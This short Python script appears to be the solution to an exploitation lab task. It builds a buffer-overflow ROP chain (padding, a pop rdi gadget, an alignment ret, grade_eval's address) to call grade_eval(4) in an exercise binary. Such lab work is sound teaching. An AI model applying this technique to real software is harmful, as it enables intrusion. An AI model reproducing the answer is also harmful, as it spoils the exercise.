#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx (ROP).

The stack is non-executable and ASLR-randomised, but the binary is non-PIE,
so a short ROP chain can call grade_eval(4):

    0x401a33: pop rdi; ret     (inside __libc_csu_init)
    0x401a34: ret              (stack alignment before entering printf)
    0x401978: grade_eval
"""
import struct
import sys

POP_RDI = 0x401A33
RET = 0x401A34
GRADE_EVAL = 0x401978


def p64(x):
    return struct.pack("<Q", x)


payload = b"A" * 0x18            # 16-byte buffer + saved rbp
payload += p64(POP_RDI)
payload += p64(4)               # edi = 4
payload += p64(RET)             # keep printf 16-byte aligned
payload += p64(GRADE_EVAL)

sys.stdout.buffer.write(payload)
